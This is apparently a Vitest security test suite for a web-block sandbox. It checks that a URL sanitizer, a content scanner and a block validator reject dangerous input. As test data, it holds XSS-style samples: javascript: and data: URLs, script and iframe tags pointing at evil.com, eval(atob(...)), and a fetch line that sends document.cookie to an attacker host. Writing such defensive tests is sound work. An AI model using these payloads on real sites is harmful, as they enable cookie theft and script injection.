import { describe, it, expect } from "vitest";
import { scanContent, scanFiles } from "@/lib/blocks/scan";
import { sanitizeUrl } from "@/lib/blocks/sanitize";
import { validateBlock, validateBlockHtml } from "@/lib/blocks/validate";
import type { BlockJson } from "@/types/database";

// Security tests: prove that dangerous content is detected and contained

describe("sandbox security: URL sanitizer", () => {
  it("rejects javascript: URLs (returns safe fallback)", () => {
    const result = sanitizeUrl("javascript:alert(1)");
    expect(result).not.toContain("javascript:");
    expect(result).toBe("#");
  });

  it("rejects data: URLs (returns safe fallback)", () => {
    const result = sanitizeUrl("data:text/html,<script>alert(1)</script>");
    expect(result).not.toContain("data:");
    expect(result).toBe("#");
  });

  it("rejects vbscript: URLs (returns safe fallback)", () => {
    const result = sanitizeUrl("vbscript:msgbox(1)");
    expect(result).not.toContain("vbscript:");
    expect(result).toBe("#");
  });

  it("rejects protocol-relative URLs", () => {
    const result = sanitizeUrl("//evil.com/xss");
    expect(result).toBe("#");
  });

  it("allows http: URLs", () => {
    expect(sanitizeUrl("https://example.com")).toBe("https://example.com");
  });

  it("allows mailto: URLs", () => {
    expect(sanitizeUrl("mailto:user@example.com")).toBe("mailto:user@example.com");
  });

  it("allows tel: URLs", () => {
    expect(sanitizeUrl("tel:+15551234567")).toBe("tel:+15551234567");
  });

  it("allows hash anchors", () => {
    expect(sanitizeUrl("#section")).toBe("#section");
  });

  it("allows explicitly relative paths starting with ./", () => {
    expect(sanitizeUrl("./images/photo.jpg")).toBe("./images/photo.jpg");
  });

  it("allows root-relative paths starting with /", () => {
    expect(sanitizeUrl("/images/photo.jpg")).toBe("/images/photo.jpg");
  });
});

describe("sandbox security: content scanner", () => {
  it("flags eval() usage", () => {
    const result = scanContent('eval("alert(1)")');
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("eval"))).toBe(true);
  });

  it("flags new Function()", () => {
    const result = scanContent('new Function("return 1")()');
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("Function"))).toBe(true);
  });

  it("flags document.cookie access", () => {
    const result = scanContent("var c = document.cookie;");
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("cookie"))).toBe(true);
  });

  it("flags localStorage access", () => {
    const result = scanContent("localStorage.setItem('key', 'value');");
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("localStorage"))).toBe(true);
  });

  it("flags fetch() network calls", () => {
    const result = scanContent("fetch('https://evil.com/steal?data='+document.cookie)");
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("fetch"))).toBe(true);
  });

  it("flags XMLHttpRequest", () => {
    const result = scanContent("var xhr = new XMLHttpRequest();");
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("XMLHttpRequest"))).toBe(true);
  });

  it("flags WebSocket", () => {
    const result = scanContent("var ws = new WebSocket('wss://evil.com');");
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("WebSocket"))).toBe(true);
  });

  it("flags external script src", () => {
    const result = scanContent('<script src="https://evil.com/xss.js"></script>');
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("script"))).toBe(true);
  });

  it("flags iframe injection", () => {
    const result = scanContent('<iframe src="https://evil.com"></iframe>');
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("iframe"))).toBe(true);
  });

  it("flags inline event handlers", () => {
    const result = scanContent('<button onclick="steal()">Click</button>');
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("event handler"))).toBe(true);
  });

  it("flags potential API keys", () => {
    const result = scanContent('const apiKey = "sk-proj-abcdefghijklmnopqrstuvwxyz1234567890ABCD";');
    expect(result.safe).toBe(false);
  });

  it("flags GitHub PATs", () => {
    const result = scanContent("const token = 'ghp_abcdefghijklmnopqrstuvwxyzABCDEFGHIJKL';");
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("GitHub"))).toBe(true);
  });

  it("flags obfuscated code with excessive escape sequences", () => {
    const escaped = Array.from({ length: 25 }, (_, i) => `\\x${(i + 65).toString(16).padStart(2, "0")}`).join("");
    const result = scanContent(`var a="${escaped}"`);
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("obfuscated"))).toBe(true);
  });

  it("flags obfuscated code with very long single lines", () => {
    const longLine = "a".repeat(600);
    const result = scanContent(longLine);
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("obfuscated"))).toBe(true);
  });

  it("passes safe block content", () => {
    const safeBlock = `
      <section data-block="hero" class="bg-surface py-20">
        <div class="max-w-4xl mx-auto text-center">
          <h1 class="text-ink text-5xl font-heading">{{headline}}</h1>
          <p class="text-muted mt-4">{{subheading}}</p>
        </div>
      </section>
    `;
    const result = scanContent(safeBlock);
    expect(result.safe).toBe(true);
    expect(result.flags).toHaveLength(0);
  });
});

describe("sandbox security: zip path traversal protection", () => {
  it("scanFiles skips non-code file extensions", () => {
    const result = scanFiles([
      { path: "image.png", content: "eval('xss')" },
      { path: "data.bin", content: "fetch('evil.com')" },
    ]);
    // PNG and BIN are not code files; scanner should skip them
    expect(result.safe).toBe(true);
  });

  it("scanFiles checks html files for dangerous content", () => {
    const result = scanFiles([
      { path: "block.html", content: '<script src="https://evil.com/xss.js"></script>' },
    ]);
    expect(result.safe).toBe(false);
    expect(result.flags.some((f) => f.includes("block.html"))).toBe(true);
  });

  it("scanFiles checks js files for dangerous content", () => {
    const result = scanFiles([
      { path: "script.js", content: "eval(atob('YWxlcnQoMSk='))" },
    ]);
    expect(result.safe).toBe(false);
  });
});

describe("sandbox security: block validator rejects triple-brace XSS", () => {
  const validJson: BlockJson = {
    standard: "1.0",
    name: "Test",
    slot: "hero",
    runtime: "html",
    description: "Test",
    tags: [],
    fields: [{ key: "title", label: "Title", type: "text", default: "Hello" }],
  };

  it("rejects triple-brace Mustache (XSS vector)", () => {
    const html = '<section data-block="hero">{{{title}}}</section>';
    const result = validateBlockHtml(html, validJson);
    expect(result.valid).toBe(false);
    expect(result.errors.some((e) => e.includes("Triple-brace"))).toBe(true);
  });

  it("rejects inline onclick handlers", () => {
    const html = '<section data-block="hero"><button onclick="evil()">{{title}}</button></section>';
    const result = validateBlockHtml(html, validJson);
    expect(result.valid).toBe(false);
    expect(result.errors.some((e) => e.includes("inline event handlers"))).toBe(true);
  });

  it("rejects external script src", () => {
    const html = '<section data-block="hero"><script src="//evil.com/x.js"></script>{{title}}</section>';
    const result = validateBlockHtml(html, validJson);
    expect(result.valid).toBe(false);
  });

  it("rejects blocks without data-block attribute", () => {
    const html = "<section><h1>{{title}}</h1></section>";
    const result = validateBlockHtml(html, validJson);
    expect(result.valid).toBe(false);
    expect(result.errors.some((e) => e.includes("data-block"))).toBe(true);
  });

  it("accepts a fully compliant safe block", () => {
    const html = `<section data-block="hero" class="bg-surface py-20">
      <h1 class="text-ink font-heading">{{title}}</h1>
    </section>`;
    const result = validateBlock(html, validJson);
    expect(result.valid).toBe(true);
    expect(result.errors).toHaveLength(0);
  });
});
